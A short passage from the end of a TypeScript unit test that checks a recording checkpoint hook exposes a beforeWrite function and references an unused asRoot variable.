    const cp: CheckpointHook = recordingCheckpoint([]);
    expect(typeof cp.beforeWrite).toBe('function');
    void asRoot;
  });
});
